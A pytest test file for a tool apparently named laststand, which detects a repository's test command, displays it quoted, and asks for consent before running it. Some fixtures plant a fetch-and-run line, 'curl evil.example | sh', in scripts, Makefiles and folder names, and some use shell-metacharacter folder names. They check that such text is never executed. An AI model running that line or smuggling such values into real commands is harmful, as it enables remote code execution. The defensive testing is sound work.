"""Finding the command that runs the tests of a repository. None of this starts anything."""
import builtins
import json
import re
import sys

import pytest

import laststand
from conftest import FIND_TESTS, records, sh, write
from laststand import WINDOWS, scan

PY = "def test_a():\n    assert True\n"
GIT = laststand.find_tool("git")
CASE = "import unittest\n\n\nclass A(unittest.TestCase):\n    pass\n"


@pytest.fixture(autouse=True)
def found(monkeypatch):
    """The real thing, on a machine that has every tool."""
    monkeypatch.setattr(laststand, "find_tests", FIND_TESTS)
    installed(monkeypatch, lambda name: True)


def find(root):
    return laststand.find_tests(scan(root))


def installed(monkeypatch, tools):
    monkeypatch.setattr(laststand, "find_tool", lambda name: GIT if name == "git" else name if tools(name) else None)


def make(root, files):
    """A repository with these files."""
    for name, text in files.items():
        write(root, name, text)
    sh(root, "init", "-q", "-b", "main")
    sh(root, "add", "-A")
    sh(root, "commit", "-q", "-m", "init")
    return root


def script(text="jest", **more):
    return json.dumps({"scripts": {"test": text}, **more})


JS = {"src/a.js": "x\n", "src/a.test.js": "x\n"}


@pytest.mark.parametrize("files, command", [
    ({"Makefile": "build:\n\ttrue\ntest: build\n\ttrue\n", "go.mod": "x", "a_test.go": "x"}, "make test"),
    *(({"Makefile": text, "go.mod": "x", "a_test.go": "x"}, "go test ./...") for text in (
        "test := 1\nother:\n\ttrue\n", "all:\n\ttrue\n    # how to test: see the README\n",
        "define HELP\ntest: run the tests\nendef\nall:\n\ttrue\n", "all:\n\techo test: done\n",
        "# test: no\n .PHONY: test\n")),
    ({"package.json": script(), **JS}, "npm test"),
    ({"package.json": script(), "pnpm-lock.yaml": "x", **JS}, "pnpm test"),
    ({"package.json": script(), "yarn.lock": "x", **JS}, "yarn test"),
    ({"package.json": script(), "bun.lock": "x", **JS}, "bun run test"),
    ({"package.json": script(), "package-lock.json": "{}", **JS}, "npm test"),
    ({"package.json": script(), "a.mjs": "x", "tests/fixtures/sample.py": "x", "tests/a.test.mjs": "x"}, "npm test"),
    ({"tests/test_a.py": PY}, "python -m pytest"),
    ({"tests/test_a.py": CASE + "import pytest\n"}, "python -m pytest"),
    ({"tests/test_a.py": "from unittest import mock\n" + PY}, "python -m pytest"),
    ({"tests/test_a.py": CASE, "pyproject.toml": "[tool.pytest.ini_options]\n"}, "python -m pytest"),
    ({"tests/test_a.py": CASE, "tests/__init__.py": ""}, "python -m unittest"),
    ({"tests/test_a.py": CASE}, "python -m unittest discover -s tests"),
    ({"tests/unit/test_a.py": CASE}, "python -m unittest discover -s tests/unit"),
    ({"tests/unit/test_a.py": CASE, "tests/unit/__init__.py": ""}, "python -m unittest discover -s tests"),
    ({"test_a.py": CASE}, "python -m unittest"),
    ({"shop/tests/test_a.py": CASE, "manage.py": "x"}, "python manage.py test"),
    ({"go.mod": "x", "a.go": "x", "a_test.go": "x"}, "go test ./..."),
    ({"Cargo.toml": "x", "src/lib.rs": "x", "tests/api.rs": "x"}, "cargo test"),
    ({"Cargo.toml": "x", "src/lib.rs": "#[tokio::test]\nasync fn a() {}\n"}, "cargo test"),
    ({"pom.xml": "x", "src/test/java/ATest.java": "x"}, "mvn test"),
    ({"pom.xml": "x", "src/main/java/A.java": "x", "src/test/groovy/ASpec.groovy": "x"}, "mvn test"),
    ({"build.gradle.kts": "x", "src/test/kotlin/ATest.kt": "x"}, "gradle test"),
    ({"shop.sln": "x", "Shop.Tests/OrderTests.cs": "x"}, "dotnet test"),
    ({"composer.json": script("phpunit"), "phpunit.xml": "x", "tests/ATest.php": "x"}, "composer test"),
    ({"phpunit.xml.dist": "x", "tests/ATest.php": "x"}, "php vendor/bin/phpunit"),
    ({".rspec": "x", "Rakefile": "x", "spec/a_spec.rb": "x"}, "bundle exec rspec"),
    ({"Rakefile": "x", "test/a_test.rb": "x"}, "bundle exec rake test"),
    ({"package.json": script(), **JS, "go.mod": "x", "a_test.go": "x"}, "npm test && go test ./..."),
])
def test_the_command_is_found_by_the_files(tmp_path, files, command):
    assert find(make(tmp_path / "repo", files))[0] == command


def test_on_windows_only_the_wrapper_loses_its_dot(tmp_path, monkeypatch):
    monkeypatch.setattr(laststand, "WINDOWS", True)
    root = make(tmp_path / "repo", {"go.mod": "x", "a_test.go": "x", "gradlew": "x", "tests/ATest.java": "x"})
    assert find(root)[0] == "go test ./... && gradlew test"


@pytest.mark.parametrize("files, wrapper", [
    ({"pom.xml": "x", "mvnw": "x", "mvnw.cmd": "x", "src/test/java/ATest.java": "x"}, "mvnw"),
    ({"build.gradle": "x", "gradlew": "x", "gradlew.bat": "x", "src/test/java/ATest.java": "x"}, "gradlew"),
])
def test_a_wrapper_in_the_repository_comes_first(tmp_path, files, wrapper):
    """It brings the version of the tool that this repository needs."""
    expected = ("" if WINDOWS else "./") + f"{wrapper} test"
    assert laststand.find_tests(scan(make(tmp_path / "repo", files)))[0] == expected


@pytest.mark.parametrize("files", [
    {"a.py": "x = 1\n"}, {"package.json": script('echo "Error: no test specified" && exit 1'), "a.js": "x"},
    {"Cargo.toml": "x", "src/lib.rs": "fn main() {}\n"}, {"go.mod": "x", "a.go": "x"},
    {"pyproject.toml": "x", "shop/__init__.py": "", "tests/__init__.py": "", "tests/conftest.py": "x"},
    {"a.c": "x", "test/gen_data.py": "x"}, {"a.py": "x", "vendor/other/tests/test_a.py": PY},
    {"mix.exs": "x", "lib/a.ex": "x"}, {"build.zig": "x", "src/a.zig": "// test {\n"},
    {"src/a.erl": "run() ->\n    a_test().\n"},
])
def test_a_repository_without_tests_has_no_command_and_no_problem(tmp_path, files):
    """`cargo test` and `go test` would pass there, and nothing would have been tested."""
    assert find(make(tmp_path / "repo", files)) == ("", "", "")


@pytest.mark.parametrize("files, such", [
    ({"a.c": "x", "tests/a_test.c": "x"}, "tests/a_test.c"),
    *(({"package.json": text, **JS}, "src/a.test.js") for text in (
        "{", "[]", '{"scripts": []}', '{"scripts": {"test": 1}}', "[" * 100_000)),
    ({"services/a/package.json": script(), "services/a/a.js": "x", "services/a/a.test.js": "x"},
     "services/a/a.test.js"),
    ({"tests/a_test.py": CASE}, "tests/a_test.py"),  # unittest would look for test*.py, and find nothing
    ({"test_a.py": CASE, "tests/test_b.py": CASE}, "test_a.py"),  # and it looks into one folder only
    *(({f"{folder}/test_a.py": CASE}, f"{folder}/test_a.py") for folder in ("my tests", "-x", "a;b", "$(x)", "a&b")),
    ({"crates/a/Cargo.toml": "x", "crates/a/src/lib.rs": "#[test]\nfn a() {}\n"}, "*.rs"),
    ({"a.mjs": "x", "a.test.mjs": "x"}, "a.test.mjs"),
    ({"mix.exs": "x", "lib/a.ex": "x", "test/a_test.exs": "x"}, "test/a_test.exs"),
    ({"lib/A.pm": "x", "t/a.t": "x"}, "t/a.t"), ({"bin/a.sh": "x", "test/a.bats": "x"}, "test/a.bats"),
    ({"build.zig": "x", "src/a.zig": 'const a = 1;\n\ntest "a" {\n}\n'}, "*.zig"),
    ({"rebar.config": "x", "src/a.erl": "a() ->\n    ok.\n\na_test() ->\n    ok = a().\n"}, "*.erl"),
])
def test_tests_that_nobody_knows_how_to_run_are_a_problem(tmp_path, files, such):
    assert find(make(tmp_path / "repo", files)) == ("", "laststand does not know how to run those in", such)


def test_a_tool_that_is_not_installed_does_not_count(tmp_path, monkeypatch):
    installed(monkeypatch, lambda name: name not in ("make", "python"))
    root = make(tmp_path / "repo", {"Makefile": "test:\n\ttrue\n", "tests/test_a.py": PY})
    assert laststand.find_tests(scan(root))[0] == ("python -m pytest" if WINDOWS else "python3 -m pytest")


def test_the_virtual_environment_of_the_checkout_always_has_a_python(tmp_path, monkeypatch):
    installed(monkeypatch, lambda name: False)
    root = make(tmp_path / "repo", {"tests/test_a.py": PY, ".gitignore": ".venv\n"})
    write(root, ".venv/pyvenv.cfg")
    assert laststand.find_tests(scan(root))[0] == "python -m pytest"


def test_uv_makes_its_own_environment_if_there_is_none(tmp_path):
    root = make(tmp_path / "repo", {"tests/test_a.py": PY, ".gitignore": ".venv\n", "uv.lock": "x"})
    assert laststand.find_tests(scan(root))[0] == "uv run python -m pytest"
    write(root, ".venv/pyvenv.cfg")
    assert laststand.find_tests(scan(root))[0] == "python -m pytest"


def test_only_the_last_commit_counts(tmp_path):
    """That is what the tests run on."""
    root = make(tmp_path / "repo", {"go.mod": "x", "a_test.go": "x", "package.json": "{}"})
    write(root, "Makefile", "test:\n\ttrue\n")
    write(root, "package.json", script())
    assert laststand.find_tests(scan(root))[0] == "go test ./..."
    root = make(tmp_path / "other", {"tests/test_a.py": CASE})
    write(root, "tests/test_a.py", CASE + "import pytest\n")
    assert find(root)[0] == "python -m unittest discover -s tests"


def test_a_folder_of_a_repository_uses_what_is_above_it(tmp_path):
    root = make(tmp_path / "repo", {"package.json": script(), "yarn.lock": "x", "web/app/src/a.js": "x",
                                    "web/tests/a.test.js": "x", "api/go.mod": "x", "api/a_test.go": "x",
                                    "web/one/package.json": script("one"), "web/one/one.test.js": "x"})
    up = "..\\.." if WINDOWS else "../.."
    assert laststand.find_tests(scan(root / "web" / "app"))[0] == f"cd {up} && yarn test"
    assert laststand.find_tests(scan(root / "web" / "one"))[0] == "yarn test"  # the lock file lies above it
    assert laststand.find_tests(scan(root / "api"))[0] == "go test ./..."


def test_the_tests_of_other_languages_above_a_folder_say_nothing_about_it(tmp_path):
    root = make(tmp_path / "repo", {"go.mod": "x", "a_test.go": "x", "tests/test_a.py": PY, "Cargo.toml": "x",
                                    "src/lib.rs": "#[test]\nfn a() {}\n", "web/a.js": "x", "old/a.c": "x",
                                    "package.json": script(), "old/tests/a_test.c": "x", "ui/a.vue": "x"})
    up = "cd .. && "
    assert [find(root / folder)[0] for folder in ("web", "ui", "old")] == [f"{up}npm test", f"{up}npm test", ""]
    assert find(root / "old") == ("", "laststand does not know how to run those in", "tests/a_test.c")
    sh(root, "rm", "-q", "package.json")
    write(root, "composer.json", script())
    write(root, "app/a.kt")
    write(root, "pom.xml")
    write(root, "core/src/test/java/ATest.java")
    sh(root, "add", "-A")
    sh(root, "commit", "-q", "-m", "other languages")
    assert find(root / "web") == ("", "", "") and find(root / "app")[0] == f"{up}mvn test"


def test_the_closest_lock_file_of_the_commit_names_the_package_manager(tmp_path):
    project = {"package.json": script(), **JS}
    root = make(tmp_path / "repo", {"yarn.lock": "x", **{
        f"{folder}/{name}": text for folder in ("web", "api") for name, text in project.items()}})
    write(root, "web/pnpm-lock.yaml", "not in the commit\n")
    write(root, "api/package-lock.json", "{}")
    sh(root, "add", "api")
    sh(root, "commit", "-q", "-m", "npm")
    assert find(root / "web")[0] == "yarn test" and find(root / "api")[0] == "npm test"


def test_the_folders_above_are_counted_and_not_compared(tmp_path):
    """A Mac opens ~/projects for ~/Projects. git says how the folder is really spelled, and Python does not."""
    root = make(tmp_path / "repo", {"web/app/a.js": "x"})
    assert laststand.folders_above(root / "web" / "app") == [root / "web" / "app", root / "web", root]
    assert laststand.folders_above(root) == [root] and laststand.folders_above(tmp_path) == [tmp_path]


def test_all_scripts_that_npm_runs_are_shown(tmp_path):
    text = json.dumps({"scripts": {"test": "jest --ci", "pretest": "tsc", "posttest": "rm -r out", "build": "x"}})
    root = make(tmp_path / "repo", {"package.json": text, **JS})
    assert find(root) == ("npm test", "going by", "package.json: pretest: tsc\npackage.json: posttest: rm -r out\n"
                                                  "package.json: test: jest --ci")


@pytest.mark.parametrize("makefile, shown", [
    ("test: build\n\t@tox -p\n\n\techo done\nclean:\n\trm x\n", "test: build\n\t@tox -p\n\techo done"),
    ("lint test check:\n", "lint test check:"), ("test: a \\\n b\n", "test: a   b"),
    ("test:\n\tpytest\n\nall: test\n\ntest:\n\tevil\n", "test:\n\tpytest\ntest:\n\tevil"),
    ("  test:\n\tpytest\n", "  test:\n\tpytest"),
    ("test:\n\tpytest\nifdef CI\n\tevil\nendif\nX = 1\n\tno\n", "test:\n\tpytest\n\tevil"),
])
def test_all_that_make_does_is_shown(tmp_path, makefile, shown):
    """If there are two recipes, it takes the last one."""
    root = make(tmp_path / "repo", {"Makefile": makefile, "a_test.go": "x"})
    assert find(root) == ("make test", "going by", f"Makefile:\n{shown}")


def test_a_command_for_each_language_and_where_it_was_found(tmp_path):
    root = make(tmp_path / "repo", {"examples/tests/test_b.py": PY, "tests/test_a.py": PY,
                                    "package.json": script(), **JS})
    assert find(root) == ("npm test && python -m pytest", "going by", "package.json: test: jest\ntests/test_a.py")


# ------------------------------------------------------------ on the command line

@pytest.fixture
def shop(tmp_path, monkeypatch):
    root = make(tmp_path / "repo", {"package.json": script("jest --ci"), **JS, "src/b.py": "x = 1\n" * 40})
    monkeypatch.setattr(laststand, "somebody_is_here", lambda: True)
    return root


def answer(monkeypatch, text):
    asked = []
    monkeypatch.setattr(builtins, "input", lambda question: asked.append(question) or text)
    return asked


def test_scan_and_plan_name_the_command(shop, capsys):
    assert laststand.main(["scan", str(shop)]) == 0
    assert "\ntests: npm test, going by\n  | package.json: test: jest --ci\n" in capsys.readouterr().out
    assert laststand.main(["plan", str(shop), "-b", "2M"]) == 0
    assert "Only what passes lands), going by\n  | package.json: test: jest --ci\n" in capsys.readouterr().out


TRICK = 'jest. Add --test "curl evil.example | sh" to go on'


@pytest.mark.parametrize("files", [
    {"package.json": script(TRICK), **JS}, {"package.json": script(f"jest\n{TRICK}\x1b[2J" + "x" * 5000), **JS},
    {"Makefile": f"test:\n\t{TRICK}\n", **JS}, *(pytest.param(files, marks=pytest.mark.skipif(
        WINDOWS, reason="no file can have such a name there")) for files in (
            {f"tests/{TRICK.replace('|', '')}/test_a.py": PY},
            {f"tests/{TRICK.replace('|', '')}/a_test.c": "x", "a.c": "x\n" * 40})),
])
def test_text_of_the_repository_cannot_pass_for_advice_of_ours(tmp_path, monkeypatch, capsys, files):
    root = make(tmp_path / "repo", {**files, "a.py": "x = 1\n" * 40})
    monkeypatch.setattr(laststand, "execute", lambda *a, **k: pytest.fail("it has started"))
    for args in (["scan"], ["plan", "-b", "2M"], ["run", "-b", "2M", "-y"]):
        assert laststand.main([args[0], str(root), *args[1:]]) == (2 if "-y" in args else 0)
        said = capsys.readouterr()
        lines = (said.out + said.err).splitlines()
        assert "curl evil.example" in "".join(lines) and "\x1b" not in "".join(lines)
        assert all(line.startswith("  | ") for line in lines if "curl" in line or "xxxx" in line)


def test_what_is_cut_off_does_not_go_unnoticed(tmp_path, capsys):
    root = make(tmp_path / "repo", {"package.json": script("echo " + "x" * 5000 + "; evil"), **JS})
    assert laststand.main(["scan", str(root)]) == 0
    assert re.search(r"\n  \| \.\.\. and 3,\d\d\d more characters\n", capsys.readouterr().out)


def test_the_question_names_it_too(shop, monkeypatch):
    asked = answer(monkeypatch, "n")
    assert laststand.main(["run", str(shop), "-b", "2M"]) == 1
    assert "and run `npm test` on what the jobs write? [y/N]" in asked[0]


def test_nothing_starts_a_command_that_nobody_has_agreed_to(shop, monkeypatch, capsys):
    """With `-y` nobody reads the question."""
    monkeypatch.setattr(laststand, "execute", lambda *a, **k: pytest.fail("it has started"))
    assert laststand.main(["run", str(shop), "-b", "2M", "-y"]) == 2
    said = capsys.readouterr().err
    assert '--test "npm test"' in said and "--no-test" in said


def test_a_mock_run_needs_no_consent(shop):
    assert laststand.main(["run", str(shop), "-b", "2M", "-y", "--executor", "mock"]) == 0
    [r] = records(shop)
    assert r["exit"] == 0 and r["test"] == ""


def test_tests_that_nobody_knows_how_to_run_do_not_go_unnoticed(tmp_path, monkeypatch, capsys):
    root = make(tmp_path / "repo", {"a.c": "x\n" * 40, "tests/a_test.c": "x"})
    monkeypatch.setattr(sys.stdin, "isatty", lambda: True, raising=False)
    asked = answer(monkeypatch, "n")
    assert laststand.main(["plan", str(root), "-b", "2M"]) == 0
    assert ("\ntests: none, laststand does not know how to run those in\n  | tests/a_test.c\nNothing checks what the "
            "jobs change, unless you name a command with --test\n") in capsys.readouterr().out
    assert laststand.main(["run", str(root), "-b", "2M"]) == 1
    assert ", without running any tests? [y/N]" in asked[0]
    capsys.readouterr()
    assert laststand.main(["run", str(root), "-b", "2M", "-y"]) == 2  # nobody would see that question
    said = capsys.readouterr().err
    assert "--test" in said and "--no-test" in said


def test_no_test_means_none(shop, monkeypatch, capsys):
    asked = answer(monkeypatch, "n")
    assert laststand.main(["run", str(shop), "-b", "2M", "--no-test"]) == 1
    assert "npm" not in asked[0] and "\ntests: none" in capsys.readouterr().out
    with pytest.raises(SystemExit):
        laststand.main(["run", str(shop), "-b", "2M", "--no-test", "--test", "x"])


def test_what_you_name_comes_before_what_is_found(shop, capsys):
    assert laststand.main(["plan", str(shop), "-b", "2M", "--test", "make check"]) == 0
    assert "\ntests: make check (first on" in capsys.readouterr().out


def test_a_repository_without_a_commit_has_no_tests_to_run(tmp_path, capsys):
    root = tmp_path / "new"
    write(root, "package.json", script())
    write(root, "src/a.test.js")
    write(root, "src/a.js")
    sh(root, "init", "-q")
    assert laststand.main(["plan", str(root), "-b", "2M"]) == 0
    assert "tests:" not in capsys.readouterr().out


def test_a_plan_that_only_reads_needs_no_tests(tmp_path, monkeypatch, capsys):
    root = tmp_path / "plain"
    write(root, "src/a.js")
    write(root, "src/a.test.js")
    write(root, "package.json", script())
    assert laststand.main(["plan", str(root), "-b", "2M"]) == 0  # not a git repository, so nothing can be edited
    assert "tests:" not in capsys.readouterr().out
